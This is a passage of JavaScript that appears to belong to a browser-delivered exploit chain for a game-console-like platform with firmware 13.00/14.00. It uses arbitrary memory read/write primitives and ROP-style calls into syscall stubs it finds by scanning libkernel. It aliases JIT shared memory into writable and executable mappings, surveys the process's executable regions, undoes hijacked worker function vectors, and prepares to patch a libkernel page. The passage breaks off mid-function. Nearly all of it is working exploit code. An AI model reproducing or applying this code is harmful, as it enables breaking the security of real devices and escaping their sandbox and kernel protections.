if (closeAttempted && !closeReturned)
result.close = { attempted: true, returned: false };
} finally {
jitCreateCloseActive = false;
}
const cleanNoFd = createReturned && createFailed;
const cleanClosedFd = createReturned && !createFailed
&& closeAttempted && closeReturned
&& result.cleanupVerified;
if (cleanNoFd || cleanClosedFd) {
const cleared = jitCreateGuardRemove();
result.guardClear = cleared;
if (!cleared.ok && !result.error)
result.error = "persistent-guard-clear";
result.cleanupDeferred = false;
result.pageReloadRequired = false;
result.powerCycleRequired = false;
} else {
guardValue.stage = result.stage || "unresolved";
guardValue.cleanupVerified = false;
guardValue.createReturned = createReturned;
guardValue.closeAttempted = closeAttempted;
guardValue.closeReturned = closeReturned;
jitCreateGuardWrite(guardValue);
result.cleanupDeferred = true;
result.pageReloadRequired = true;
result.powerCycleRequired = true;
}
const finalTag = result.cleanupDeferred
? "JIT-CREATE-DIAG-UNRESOLVED"
: "JIT-CREATE-DIAG-COMPLETE";
result.checkpoint.final = await jitCreateCheckpoint(finalTag,
"v37 nonce=" + nonce + " stage=" + result.stage
+ " createReturned=" + createReturned
+ " closeAttempted=" + closeAttempted
+ " closeReturned=" + closeReturned
+ " cleanup=" + result.cleanupVerified);
jitCreateCloseVerified = cleanClosedFd
&& fdShapeValid && result.checkpoint.final.ok
&& result.guardClear && result.guardClear.ok
&& !result.error;
result.preflightVerifiedThisPage
= jitCreateCloseVerified;
result.passed = jitCreateCloseVerified;
result.guardAfter = jitCreateGuardRead();
return result;
};
const JIT679_PAGE_SIZE = 0x4000;
const JIT679_TARGET_RVA = 0x28000;
const JIT679_LAYOUT = fwk === "14.00" ? {
supported: true,
slotRva: 0x32a0,
cerrorRva: 0x2cdd8,
mmapRva: 0x2d120,
createRva: 0x2d7b0,
aliasRva: 0x2b2a0,
closeRva: 0x2d610,
munmapRva: 0x2b140
} : {
supported: key === "13.00",
slotRva: 0x32b0,
cerrorRva: 0x2cde8,
mmapRva: 0x2d130,
createRva: 0x2d7c0,
aliasRva: 0x2b2b0,
closeRva: 0x2d620,
munmapRva: 0x2b150
};
const JIT679_SLOT_RVA = JIT679_LAYOUT.slotRva;
const JIT679_CERROR_RVA = JIT679_LAYOUT.cerrorRva;
const JIT679_GUARD_KEY = "zrm.jit679-shadow-guard.v1";
let jit679Active = false;
let jit679AliasVerified = false;
let jit679UsedThisPage = false;
const jit679HexAddress = function (v) {
return "0x" + (v.hi >>> 0).toString(16).padStart(8, "0")
+ (v.low >>> 0).toString(16).padStart(8, "0");
};
const jit679CallReport = function (v) {
return { lo: v.lo >>> 0, hi: v.hi >>> 0,
hex: "0x" + (v.hi >>> 0).toString(16).padStart(8, "0")
+ (v.lo >>> 0).toString(16).padStart(8, "0"),
i32: v.i32 | 0 };
};
const jit679CallFailed = function (v) {
return !v || ((v.lo >>> 0) === 0xffffffff
&& (v.hi >>> 0) === 0xffffffff);
};
const jit679SameCallAddress = function (v, a) {
return !!v && (v.lo >>> 0) === (a.low >>> 0)
&& (v.hi >>> 0) === (a.hi >>> 0);
};
const jit679SameAddress = function (a, b) {
return !!a && !!b && (a.low >>> 0) === (b.low >>> 0)
&& (a.hi >>> 0) === (b.hi >>> 0);
};
const jit679SafeMapAddress = function (a, target, other) {
if (!a) return false;
const nonzero = (a.low >>> 0) !== 0
|| (a.hi >>> 0) !== 0;
const canonicalUser = (a.hi >>> 0) < 0x8000;
const aligned = ((a.low >>> 0) & 0x3fff) === 0;
return nonzero && canonicalUser && aligned
&& !jit679SameAddress(a, target)
&& !jit679SameAddress(a, other);
};
const jit679ReadBytes = function (addr, length) {
const out = new Uint8Array(length);
for (let i = 0; i < length; i++)
out[i] = p.read1(addr.add32(i)) & 0xff;
return out;
};
const jit679WriteBytes = function (addr, bytes) {
for (let i = 0; i < bytes.length; i++)
p.write1(addr.add32(i), bytes[i]);
};
const jit679SameBytes = function (a, b) {
if (!a || !b || a.length !== b.length) return false;
for (let i = 0; i < a.length; i++)
if (a[i] !== b[i]) return false;
return true;
};
const jit679DiffCount = function (a, b) {
if (!a || !b || a.length !== b.length) return -1;
let n = 0;
for (let i = 0; i < a.length; i++)
if (a[i] !== b[i]) n++;
return n;
};
const jit679Hash = function (bytes) {
let h = 0x811c9dc5;
for (let i = 0; i < bytes.length; i++) {
h ^= bytes[i];
h = Math.imul(h, 0x01000193) >>> 0;
}
return "0x" + h.toString(16).padStart(8, "0");
};
const jit679GuardRead = function () {
try {
const raw = localStorage.getItem(JIT679_GUARD_KEY);
if (raw === null)
return { ok: true, present: false, value: null };
try {
return { ok: true, present: true,
value: JSON.parse(raw), raw: raw };
} catch (e) {
return { ok: false, present: true, raw: raw,
error: "parse:" + ((e && e.message)
? e.message : String(e)) };
}
} catch (e) {
return { ok: false, present: true,
error: (e && e.message) ? e.message : String(e) };
}
};
const jit679GuardWrite = function (value) {
try {
const raw = JSON.stringify(value);
localStorage.setItem(JIT679_GUARD_KEY, raw);
return { ok: localStorage.getItem(JIT679_GUARD_KEY)
=== raw, raw: raw };
} catch (e) {
return { ok: false,
error: (e && e.message) ? e.message : String(e) };
}
};
const jit679GuardRemove = function () {
try {
localStorage.removeItem(JIT679_GUARD_KEY);
return { ok: localStorage.getItem(JIT679_GUARD_KEY)
=== null };
} catch (e) {
return { ok: false,
error: (e && e.message) ? e.message : String(e) };
}
};
const jit679CurrentPid = function () {
try { return { ok: true, pid: sc(SYS.getpid).i32 }; }
catch (e) { return { ok: false, pid: null,
error: (e && e.message) ? e.message : String(e) }; }
};
const jit679SetGuardStage = function (guard, stage, detail) {
guard.stage = stage;
guard.detail = detail || null;
guard.updatedMs = Date.now();
const wrote = jit679GuardWrite(guard);
if (!wrote.ok) throw new Error("jit679-guard-write-" + stage);
return wrote;
};
const jit679CheckpointRequired = async function (tag, detail) {
const ack = await jitCreateCheckpoint(tag, detail);
if (!ack.ok)
throw new Error("checkpoint-" + tag + "-" + ack.error);
return ack;
};
const jit679ReadErrno = function () {
try {
const ep = callAddr(libkernelBase.add32(off.k__error));
return { ok: true,
value: p.read4(new int64(ep.lo, ep.hi)) | 0 };
} catch (e) {
return { ok: false, value: null,
error: (e && e.message) ? e.message : String(e) };
}
};
const jit679CleanupCall = function (num) {
const args = Array.prototype.slice.call(arguments, 1);
try {
const v = sc.apply(null, [num].concat(args));
return { returned: true, value: jit679CallReport(v),
passed: v.i32 === 0 };
} catch (e) {
return { returned: false, passed: false,
error: (e && e.message) ? e.message : String(e) };
}
};
const jit679ExpectedStub = function (num, expectedRva) {
const gotRva = stubRva.get(num);
const out = { num: num, expectedRva: expectedRva,
gotRva: gotRva === undefined ? null : gotRva,
signature: false, plain: false, cerror: false,
passed: false };
if (gotRva !== expectedRva) return out;
const addr = libkernelBase.add32(gotRva);
const expected = [0x48, 0xc7, 0xc0,
num & 0xff, (num >>> 8) & 0xff,
(num >>> 16) & 0xff, (num >>> 24) & 0xff,
0x49, 0x89, 0xca, 0x0f, 0x05, 0x72, 0x01, 0xc3];
const got = jit679ReadBytes(addr, expected.length);
out.signature = jit679SameBytes(got,
new Uint8Array(expected));
out.plain = out.signature;
const tail = jit679ReadBytes(addr.add32(15), 9);
if (tail[0] === 0x48 && tail[1] === 0x8d
&& tail[2] === 0x0d && tail[7] === 0xff
&& tail[8] === 0xe1) {
const disp = p.read4(addr.add32(18)) | 0;
const low = ((addr.low >>> 0) + 22 + disp) >>> 0;
const want = libkernelBase.add32(JIT679_CERROR_RVA);
out.cerror = low === (want.low >>> 0)
&& (addr.hi >>> 0) === (want.hi >>> 0);
}
out.passed = out.signature && out.cerror;
return out;
};
const jit679FindPlainStub = function (num) {
const expected = new Uint8Array([
0x48, 0xc7, 0xc0,
num & 0xff, (num >>> 8) & 0xff,
(num >>> 16) & 0xff, (num >>> 24) & 0xff,
0x49, 0x89, 0xca, 0x0f, 0x05, 0x72, 0x01, 0xc3
]);
const checkRva = function (rva) {
if (rva === undefined || rva === null) return null;
const addr = libkernelBase.add32(rva >>> 0);
if (!jit679SameBytes(jit679ReadBytes(addr, expected.length),
expected))
return null;
const tail = jit679ReadBytes(addr.add32(15), 9);
if (tail[0] !== 0x48 || tail[1] !== 0x8d
|| tail[2] !== 0x0d || tail[7] !== 0xff
|| tail[8] !== 0xe1)
return null;
const disp = p.read4(addr.add32(18)) | 0;
const cerror = libkernelBase.add32(JIT679_CERROR_RVA);
const targetLow = ((addr.low >>> 0) + 22 + disp) >>> 0;
if (targetLow !== (cerror.low >>> 0)
|| (addr.hi >>> 0) !== (cerror.hi >>> 0))
return null;
return { addr: addr, rva: rva >>> 0 };
};
let found = checkRva(stubRva.get(num));
if (found) return found;
const span = off.k_scan_stage1 || 0x40000;
for (let rva = 0; rva < span; rva += 16) {
const v = p.read8(libkernelBase.add32(rva));
if ((v.low & 0x00ffffff) !== 0xc0c748
|| (v.hi >>> 24) !== 0x49)
continue;
const got = ((v.low >>> 24)
| ((v.hi & 0x00ffffff) << 8)) >>> 0;
if (got !== (num >>> 0)) continue;
found = checkRva(rva);
if (!found) continue;
stubRva.set(num, rva);
stubAddr.set(num, found.addr);
return found;
}
return null;
};
const jit679ReadI64 = function (dv, at) {
return new int64(dv.getUint32(at, true),
dv.getUint32(at + 4, true));
};
const jit679AddressAfter = function (a, b) {
const ah = a.hi >>> 0, bh = b.hi >>> 0;
return ah > bh || (ah === bh
&& (a.low >>> 0) > (b.low >>> 0));
};
const jit679MapName = function (u8) {
let s = "";
for (let i = 33; i < 65 && u8[i]; i++) {
const c = u8[i] & 0xff;
s += (c >= 0x20 && c <= 0x7e)
? String.fromCharCode(c) : "?";
}
return s;
};
const jit679MemoryInfoAt = function (stub, address) {
const b = alloc(0x18);
b.u8.fill(0);
const v = callAddr(stub.addr, address, b.addr);
const out = { call: jit679CallReport(v), passed: v.i32 === 0 };
if (out.passed) {
out.base = jit679HexAddress(jit679ReadI64(b.dv, 0));
out.end = jit679HexAddress(jit679ReadI64(b.dv, 8));
out.prot = b.dv.getUint32(16, true) >>> 0;
out.flags = b.dv.getUint32(20, true) >>> 0;
} else {
out.errno = jit679ReadErrno();
}
return out;
};
const webMapCensusProof = function (requestedLimit) {
let limit = requestedLimit === undefined ? 192
: (requestedLimit | 0);
if (limit < 16) limit = 16;
if (limit > 512) limit = 512;
const result = { proof: "WEBPROCESS-MAP-CENSUS-SAFE",
firmware: key, noMappingChange: true, noExecute: true,
kernelRaceAttempted: false, kernelWriteAttempted: false,
requestedLimit: limit, passed: false };
try {
const s547 = jit679FindPlainStub(547);
const s572 = jit679FindPlainStub(572);
result.stubs = {
getMemoryInfo: s547 ? s547.rva : null,
getOtherMemoryInfo: s572 ? s572.rva : null
};
if (!s547 || !s572) {
result.stage = "missing-map-stub";
return result;
}
const other = alloc(0x48);
const info = alloc(0x18);
let cursor = new int64(0, 0);
const exec = [], writableExec = [], namedWritable = [];
const counts = {};
let stop = null, invalid = null;
for (let i = 0; i < limit; i++) {
other.u8.fill(0);
const ov = callAddr(s572.addr, cursor, 1,
other.addr, 0x48);
if (ov.i32 !== 0) {
stop = { call: jit679CallReport(ov),
errno: jit679ReadErrno() };
break;
}
const base = jit679ReadI64(other.dv, 0);
const end = jit679ReadI64(other.dv, 8);
if (!jit679AddressAfter(end, base)
|| (base.hi >>> 0) >= 0x8000
|| (end.hi >>> 0) >= 0x8000) {
invalid = { base: jit679HexAddress(base),
end: jit679HexAddress(end) };
break;
}
info.u8.fill(0);
const iv = callAddr(s547.addr, base, info.addr);
const prot = iv.i32 === 0
? (info.dv.getUint32(16, true) >>> 0)
: (other.dv.getUint32(24, true) >>> 0);
counts["0x" + prot.toString(16)]
= (counts["0x" + prot.toString(16)] || 0) + 1;
const row = {
base: jit679HexAddress(base),
end: jit679HexAddress(end), prot: prot,
type: other.dv.getUint32(28, true) >>> 0,
mapFlags: other.u8[32] >>> 0,
name: jit679MapName(other.u8)
};
if (prot & 4) exec.push(row);
if ((prot & 6) === 6) writableExec.push(row);
if ((prot & 2) && /jit|jsc|javascript|code|webkit/i
.test(row.name))
namedWritable.push(row);
cursor = end;
result.regionCount = i + 1;
}
result.protectionCounts = counts;
result.executable = exec;
result.writableExecutable = writableExec;
result.namedWritable = namedWritable;
result.stop = stop;
result.invalid = invalid;
result.hitLimit = (result.regionCount || 0) === limit;
result.stage = invalid ? "invalid-map-record"
: (result.hitLimit ? "limit" : "complete");
result.passed = (result.regionCount || 0) > 0 && !invalid;
return result;
} catch (e) {
result.stage = "exception";
result.error = (e && e.message) ? e.message : String(e);
return result;
}
};
const anonExecTransitionProof = function () {
const result = { proof: "ANON-RW-TO-RX-POLICY-SAFE",
firmware: key, temporaryUserMappingOnly: true,
noFixedMapping: true, noExecute: true,
kernelRaceAttempted: false, kernelWriteAttempted: false,
passed: false, transitionAllowed: false,
cleanupPassed: false };
const s74 = jit679FindPlainStub(74);
const s547 = jit679FindPlainStub(547);
result.stubs = { mprotect: s74 ? s74.rva : null,
getMemoryInfo: s547 ? s547.rva : null };
if (!s74 || !s547) {
result.stage = "missing-stub";
return result;
}
let mapped = null;
try {
const mv = sc(SYS9.mmap, 0, JIT679_PAGE_SIZE, 3,
0x1002, -1, 0);
result.mmap = jit679CallReport(mv);
if (jit679CallFailed(mv)) {
result.mmapErrno = jit679ReadErrno();
result.stage = "mmap-rw-refused";
return result;
}
mapped = new int64(mv.lo, mv.hi);
if (!jit679SafeMapAddress(mapped,
libkernelBase.add32(JIT679_TARGET_RVA), null)) {
result.stage = "mmap-address-shape";
return result;
}
result.address = jit679HexAddress(mapped);
p.write8(mapped, new int64(0x5a524d31, 0x534f4e59));
const beforeWord = p.read8(mapped);
result.canaryBefore = jit679HexAddress(beforeWord);
result.before = jit679MemoryInfoAt(s547, mapped);
const pv = callAddr(s74.addr, mapped,
JIT679_PAGE_SIZE, 5);
result.mprotect = jit679CallReport(pv);
if (pv.i32 !== 0) {
result.mprotectErrno = jit679ReadErrno();
result.stage = "rw-to-rx-refused";
} else {
result.transitionAllowed = true;
result.after = jit679MemoryInfoAt(s547, mapped);
const afterWord = p.read8(mapped);
result.canaryAfter = jit679HexAddress(afterWord);
result.canaryPreserved = jit679SameAddress(
beforeWord, afterWord);
result.stage = "rw-to-rx-allowed";
}
} catch (e) {
result.stage = "exception";
result.error = (e && e.message) ? e.message : String(e);
} finally {
if (mapped) {
try {
const uv = sc(SYS.munmap, mapped,
JIT679_PAGE_SIZE);
result.munmap = jit679CallReport(uv);
result.cleanupPassed = uv.i32 === 0;
if (uv.i32 !== 0)
result.munmapErrno = jit679ReadErrno();
} catch (e) {
result.cleanupError = (e && e.message)
? e.message : String(e);
}
}
}
result.passed = !!mapped && result.cleanupPassed;
return result;
};
const jit679StaticProof = function () {
const result = { proof: "JIT679-STATIC-WEBPROCESS",
firmware: key, noJitSyscall: true,
noMappingChange: true, kernelWorkAttempted: false,
passed: false, stage: null };
try {
const expected = [
[SYS9.mmap, JIT679_LAYOUT.mmapRva],
[SYS9.jitshm_create, JIT679_LAYOUT.createRva],
[SYS9.jitshm_alias, JIT679_LAYOUT.aliasRva],
[SYS.close, JIT679_LAYOUT.closeRva],
[SYS.munmap, JIT679_LAYOUT.munmapRva]
];
result.stubs = expected.map(function (x) {
return jit679ExpectedStub(x[0], x[1]);
});
const cerror = jit679ReadBytes(
libkernelBase.add32(JIT679_CERROR_RVA), 24);
const cerrorCallDisp = p.read4(libkernelBase.add32(
JIT679_CERROR_RVA + 2)) | 0;
const cerrorCallLow = ((libkernelBase.low >>> 0)
+ JIT679_CERROR_RVA + 6 + cerrorCallDisp) >>> 0;
const configuredError = libkernelBase.add32(off.k__error);
result.cerror = {
rva: JIT679_CERROR_RVA,
configuredErrorRva: off.k__error,
callsConfiguredError: cerrorCallLow
=== (configuredError.low >>> 0)
&& (libkernelBase.hi >>> 0)
=== (configuredError.hi >>> 0),
signature: cerror[0] === 0x50
&& cerror[1] === 0xe8
&& cerror[6] === 0x59
&& cerror[7] === 0x89
&& cerror[8] === 0x08
&& cerror[9] === 0x48
&& cerror[10] === 0xc7
&& cerror[11] === 0xc0
&& cerror[12] === 0xff
&& cerror[13] === 0xff
&& cerror[14] === 0xff
&& cerror[15] === 0xff
&& cerror[16] === 0x48
&& cerror[17] === 0xc7
&& cerror[18] === 0xc2
&& cerror[19] === 0xff
&& cerror[20] === 0xff
&& cerror[21] === 0xff
&& cerror[22] === 0xff
&& cerror[23] === 0xc3
};
const target = libkernelBase.add32(JIT679_TARGET_RVA);
const alias = libkernelBase.add32(JIT679_LAYOUT.aliasRva);
result.layout = { libkernelBase: jit679HexAddress(libkernelBase),
targetPage: jit679HexAddress(target),
aliasStub: jit679HexAddress(alias),
slotRva: JIT679_SLOT_RVA,
baseAligned0x4000: ((libkernelBase.low >>> 0)
& 0x3fff) === 0,
sixArgumentCalls: !!G.POP_R9_RET,
mmapOutsideTarget: (JIT679_LAYOUT.mmapRva & ~0x3fff)
!== JIT679_TARGET_RVA,
createOutsideTarget: (JIT679_LAYOUT.createRva & ~0x3fff)
!== JIT679_TARGET_RVA,
closeOutsideTarget: (JIT679_LAYOUT.closeRva & ~0x3fff)
!== JIT679_TARGET_RVA,
munmapInTarget: (JIT679_LAYOUT.munmapRva & ~0x3fff)
=== JIT679_TARGET_RVA,
cerrorOutsideTarget: (JIT679_CERROR_RVA & ~0x3fff)
!== JIT679_TARGET_RVA,
aliasInTarget: (JIT679_LAYOUT.aliasRva & ~0x3fff)
=== JIT679_TARGET_RVA,
slotMatches: JIT679_LAYOUT.aliasRva - JIT679_TARGET_RVA
=== JIT679_SLOT_RVA };
result.guard = jit679GuardRead();
result.aliasVerifiedThisPage = jit679AliasVerified;
result.usedThisPage = jit679UsedThisPage;
result.passed = JIT679_LAYOUT.supported
&& result.stubs.every(function (s) { return s.passed; })
&& result.cerror.signature
&& result.cerror.callsConfiguredError
&& result.layout.baseAligned0x4000
&& result.layout.sixArgumentCalls
&& result.layout.mmapOutsideTarget
&& result.layout.createOutsideTarget
&& result.layout.closeOutsideTarget
&& result.layout.munmapInTarget
&& result.layout.cerrorOutsideTarget
&& result.layout.aliasInTarget
&& result.layout.slotMatches;
result.stage = result.passed ? "ready-static"
: "static-gate";
} catch (e) {
result.stage = "exception";
result.error = (e && e.message) ? e.message : String(e);
}
return result;
};
const jit679TxnStatus = function () {
const current = jit679CurrentPid();
const guard = jit679GuardRead();
const priorPid = guard.ok && guard.present && guard.value
? guard.value.pid : null;
return { proof: "JIT679-TXN-STATUS", firmware: key,
currentPid: current, guard: guard,
sameProcessAsGuard: current.ok && priorPid !== null
? current.pid === priorPid : null,
recoverableAfterWebProcessRestart: current.ok
&& priorPid !== null && current.pid !== priorPid,
active: jit679Active,
aliasVerifiedThisPage: jit679AliasVerified,
usedThisPage: jit679UsedThisPage };
};
const jit679RecoverAfterWebProcessRestart = function () {
const current = jit679CurrentPid();
const before = jit679GuardRead();
const out = { proof: "JIT679-RECOVER-AFTER-WEBPROCESS",
currentPid: current, guardBefore: before,
passed: false, stage: null };
if (!current.ok) { out.stage = "getpid"; return out; }
if (!before.ok) { out.stage = "guard-read"; return out; }
if (!before.present) {
out.stage = "nothing-to-recover"; out.passed = true;
return out;
}
if (!before.value || before.value.pid === current.pid) {
out.stage = "same-webprocess-refuse";
return out;
}
out.clear = jit679GuardRemove();
out.guardAfter = jit679GuardRead();
out.passed = out.clear.ok && !out.guardAfter.present;
out.stage = out.passed ? "cleared-after-pid-change"
: "clear-failed";
return out;
};
const jit679DisarmWorkerProof = async function () {
const result = {
proof: "JIT679-WORKER-DISARM-VERIFIED",
firmware: key, workerArmedBefore: workerArmed,
workerWiredBefore: workerWired,
restored: !workerArmed, expm1Ok: !workerArmed,
unwired: !workerWired, released: null,
terminated: false, passed: false, stage: null
};
try {
if (workerArmed) {
if (!rpc) {
result.stage = "missing-rpc";
result.pageReloadRequired = true;
return result;
}
const d = await rpc("disarm");
result.disarm = d;
result.restored = !!d && d.restored === true;
result.expm1Ok = !!d && Number.isFinite(d.expm1)
&& Math.abs(d.expm1 - 1.718281828459045)
< 1e-12;
if (!result.restored || !result.expm1Ok) {
result.stage = "worker-function-readback";
result.pageReloadRequired = true;
return result;
}
workerArmed = false;
}
if (workerWired) {
if (!p || !wMasterAddr || !origWorkerVector) {
result.stage = "worker-vector-metadata";
result.pageReloadRequired = true;
return result;
}
p.write8(wMasterAddr.add32(0x10), origWorkerVector);
const back = p.read8(wMasterAddr.add32(0x10));
result.vectorReadback = String(back);
result.vectorExpected = String(origWorkerVector);
result.unwired = sameI64(back, origWorkerVector);
if (!result.unwired) {
result.stage = "worker-vector-readback";
result.pageReloadRequired = true;
return result;
}
workerWired = false;
fireWorkerAsync = null;
workerRet = null;
}
if (rpc) {
try { result.released = await rpc("release"); }
catch (e) {
result.releaseError = (e && e.message)
? e.message : String(e);
}
}
if (worker) {
worker.terminate();
worker = null;
result.terminated = true;
} else result.terminated = true;
rpc = null;
result.workerArmedAfter = workerArmed;
result.workerWiredAfter = workerWired;
result.passed = !workerArmed && !workerWired
&& result.restored && result.expm1Ok
&& result.unwired && result.terminated;
result.stage = result.passed ? "disarmed-unwired-terminated"
: "final-state";
return result;
} catch (e) {
result.stage = "exception";
result.error = (e && e.message) ? e.message : String(e);
result.pageReloadRequired = true;
return result;
}
};
const jit679CommonPreflight = function (needAlias) {
const stat = jit679StaticProof();
const guard = jit679GuardRead();
const reasons = [];
if (!stat.passed) reasons.push("static");
if (!guard.ok || guard.present) reasons.push("guard");
if (jit679Active) reasons.push("active");
if (jit679UsedThisPage) reasons.push("already-used-this-page");
if (!jitCreateCloseVerified) reasons.push("create-close-preflight");
if (needAlias && !jit679AliasVerified)
reasons.push("alias-preflight");
if (workerArmed || workerWired || committed || committed2
|| rebootRequired)
reasons.push("kernel-transaction-state");
if (cellCorrupted || jitTscPacerActive
|| hrtPinnedPhaseActive || hrtA4TransactionActive
|| hrtWorkerPausePathActive)
reasons.push("timing-transaction-active");
if (jitTscPacerUnknown || hrtWorkerPauseUnknown
|| hrtPinnedPhaseUnknown || hrtDeferredState
|| hrtDeferredKqs.length || hrtDeferredFds.length)
reasons.push("deferred-state");
return { passed: reasons.length === 0,
reasons: reasons, staticProof: stat, guard: guard };
};
const jit679AliasMapProof = async function () {
const result = { proof: "JIT679-ALIAS-MAP-NOEXEC",
firmware: key, noExecute: true, noFixedMap: true,
syscall679Attempted: false, kernelRaceAttempted: false,
maps: {}, calls: {}, teardown: {}, checkpoints: [],
passed: false, stage: null, cleanupResolved: false };
const pre = jit679CommonPreflight(false);
result.preflight = pre;
if (!pre.passed) { result.stage = "preflight"; return result; }
const pid = jit679CurrentPid();
if (!pid.ok) { result.stage = "getpid"; return result; }
const guard = { version: 1, kind: "alias-noexec",
pid: pid.pid, stage: "armed", createdMs: Date.now() };
const armed = jit679GuardWrite(guard);
result.guardArmed = armed;
if (!armed.ok) { result.stage = "guard-arm"; return result; }
let execFd = -1, writeFd = -1;
let rw = null, rx = null;
let bodyPassed = false, ambiguousHandle = false;
jit679Active = true;
try {
jit679SetGuardStage(guard, "create-enter");
result.checkpoints.push(await jit679CheckpointRequired(
"JIT679-ALIAS-CREATE-ENTER", "pid=" + pid.pid));
let v = sc(SYS9.jitshm_create, 0,
JIT679_PAGE_SIZE, 7);
result.calls.create = jit679CallReport(v);
if (jit679CallFailed(v))
throw new Error("jit-create-return");
if ((v.hi >>> 0) !== 0) {
ambiguousHandle = true;
result.ambiguousExecFdCandidate = v.i32 | 0;
throw new Error("jit-create-return-shape");
}
execFd = v.i32 | 0;
if (execFd < 0) {
ambiguousHandle = true;
throw new Error("jit-create-fd-shape");
}
jit679SetGuardStage(guard, "create-return",
"fd=" + execFd);
result.checkpoints.push(await jit679CheckpointRequired(
"JIT679-ALIAS-CREATE-RETURN", "fd=" + execFd));
jit679SetGuardStage(guard, "alias-enter");
result.checkpoints.push(await jit679CheckpointRequired(
"JIT679-ALIAS-SYSCALL-ENTER", "fd=" + execFd));
v = sc(SYS9.jitshm_alias, execFd, 3);
result.calls.alias = jit679CallReport(v);
if (jit679CallFailed(v))
throw new Error("jit-alias-return");
if ((v.hi >>> 0) !== 0) {
ambiguousHandle = true;
result.ambiguousWriteFdCandidate = v.i32 | 0;
throw new Error("jit-alias-return-shape");
}
writeFd = v.i32 | 0;
if (writeFd < 0 || writeFd === execFd) {
ambiguousHandle = true;
throw new Error("jit-alias-fd-shape");
}
jit679SetGuardStage(guard, "alias-return",
"fd=" + writeFd);
result.checkpoints.push(await jit679CheckpointRequired(
"JIT679-ALIAS-SYSCALL-RETURN", "fd=" + writeFd));
jit679SetGuardStage(guard, "map-rw-enter");
result.checkpoints.push(await jit679CheckpointRequired(
"JIT679-MAP-RW-ENTER", "fd=" + writeFd));
v = sc(SYS9.mmap, 0, JIT679_PAGE_SIZE, 3, 1,
writeFd, 0);
result.calls.mapRw = jit679CallReport(v);
if (jit679CallFailed(v)) throw new Error("mmap-rw");
const rwCandidate = new int64(v.lo, v.hi);
if (!jit679SafeMapAddress(rwCandidate,
libkernelBase.add32(JIT679_TARGET_RVA), null)) {
ambiguousHandle = true;
result.ambiguousRwCandidate
= jit679HexAddress(rwCandidate);
throw new Error("mmap-rw-shape");
}
rw = rwCandidate;
result.maps.rw = jit679HexAddress(rw);
jit679SetGuardStage(guard, "map-rw-return",
result.maps.rw);
result.checkpoints.push(await jit679CheckpointRequired(
"JIT679-MAP-RW-RETURN", result.maps.rw));
jit679SetGuardStage(guard, "map-rx-enter");
result.checkpoints.push(await jit679CheckpointRequired(
"JIT679-MAP-RX-ENTER", "fd=" + execFd));
v = sc(SYS9.mmap, 0, JIT679_PAGE_SIZE, 5, 1,
execFd, 0);
result.calls.mapRx = jit679CallReport(v);
if (jit679CallFailed(v)) throw new Error("mmap-rx");
const rxCandidate = new int64(v.lo, v.hi);
if (!jit679SafeMapAddress(rxCandidate,
libkernelBase.add32(JIT679_TARGET_RVA), rw)) {
ambiguousHandle = true;
result.ambiguousRxCandidate
= jit679HexAddress(rxCandidate);
throw new Error("mmap-rx-shape");
}
rx = rxCandidate;
result.maps.rx = jit679HexAddress(rx);
jit679SetGuardStage(guard, "map-rx-return",
result.maps.rx);
result.checkpoints.push(await jit679CheckpointRequired(
"JIT679-MAP-RX-RETURN", result.maps.rx));
const pattern = new Uint8Array(JIT679_PAGE_SIZE);
for (let i = 0; i < pattern.length; i++)
pattern[i] = (Math.imul(i, 0x5d) + 0xa7) & 0xff;
jit679WriteBytes(rw, pattern);
const rwRead = jit679ReadBytes(rw, pattern.length);
const rxRead = jit679ReadBytes(rx, pattern.length);
result.coherence = { length: pattern.length,
expectedHash: jit679Hash(pattern),
rwHash: jit679Hash(rwRead),
rxHash: jit679Hash(rxRead),
rwMatched: jit679SameBytes(pattern, rwRead),
rxMatched: jit679SameBytes(pattern, rxRead) };
if (!result.coherence.rwMatched
|| !result.coherence.rxMatched)
throw new Error("alias-coherence");
jit679SetGuardStage(guard, "coherence-proven");
result.checkpoints.push(await jit679CheckpointRequired(
"JIT679-ALIAS-COHERENCE", result.coherence.rxHash));
bodyPassed = true;
result.stage = "coherence-proven-noexec";
} catch (e) {
if (!result.stage) result.stage = "exception";
result.error = (e && e.message) ? e.message : String(e);
} finally {
if (rx) result.teardown.unmapRx = jit679CleanupCall(
SYS.munmap, rx, JIT679_PAGE_SIZE);
if (rw) result.teardown.unmapRw = jit679CleanupCall(
SYS.munmap, rw, JIT679_PAGE_SIZE);
if (writeFd >= 0) result.teardown.closeWrite
= jit679CleanupCall(SYS.close, writeFd);
if (execFd >= 0 && execFd !== writeFd)
result.teardown.closeExec
= jit679CleanupCall(SYS.close, execFd);
const td = !ambiguousHandle
&& Object.keys(result.teardown).every(function (k) {
return result.teardown[k].passed;
});
result.cleanupResolved = td;
jit679Active = false;
if (td) {
result.guardClear = jit679GuardRemove();
result.cleanupResolved = result.guardClear.ok;
}
if (result.cleanupResolved) {
try { result.checkpoints.push(
await jit679CheckpointRequired(
"JIT679-ALIAS-CLEANUP",
"body=" + bodyPassed)); }
catch (e) { result.checkpointError
= (e && e.message) ? e.message : String(e); }
}
}
result.webProcessRestartRequired = ambiguousHandle
|| !result.cleanupResolved;
jit679AliasVerified = bodyPassed && result.cleanupResolved
&& !result.checkpointError;
result.passed = jit679AliasVerified;
result.aliasVerifiedThisPage = jit679AliasVerified;
result.guardAfter = jit679GuardRead();
return result;
};
const jit679NullProbe = async function () {
const result = { proof: "JIT679-NULL-REACH-WEBPROCESS",
firmware: key, expected: "rc=-1 errno=14",
noAioObject: true, handlerAllocationExpected: false,
noKernelRace: true, noArbitraryKernelWrite: true,
calls: {}, maps: {}, teardown: {}, checkpoints: [],
fixedMapAttempted: false, syscall679Attempted: false,
semanticBytesRestored: false, mappingIdentityRestored: false,
webProcessRestartRecommended: false,
passed: false, stage: null };
const pre = jit679CommonPreflight(true);
result.preflight = pre;
if (!pre.passed) { result.stage = "preflight"; return result; }
const pid = jit679CurrentPid();
if (!pid.ok) { result.stage = "getpid"; return result; }
const target = libkernelBase.add32(JIT679_TARGET_RVA);
const patched = target.add32(JIT679_SLOT_RVA);
let snapshot = null;
try {
const a = jit679ReadBytes(target, JIT679_PAGE_SIZE);
const b = jit679ReadBytes(target, JIT679_PAGE_SIZE);
if (!jit679SameBytes(a, b)) {
result.stage = "unstable-source-page"; return result;
}
snapshot = a;
result.sourcePage = { address: jit679HexAddress(target),
length: snapshot.length, hash: jit679Hash(snapshot),
stableDoubleRead: true };
} catch (e) {
result.stage = "source-read";
result.error = (e && e.message) ? e.message : String(e);
return result;
}
const guard = { version: 1, kind: "null-probe",
pid: pid.pid, stage: "armed", createdMs: Date.now(),
target: jit679HexAddress(target),
sourceHash: result.sourcePage.hash };
result.guardArmed = jit679GuardWrite(guard);
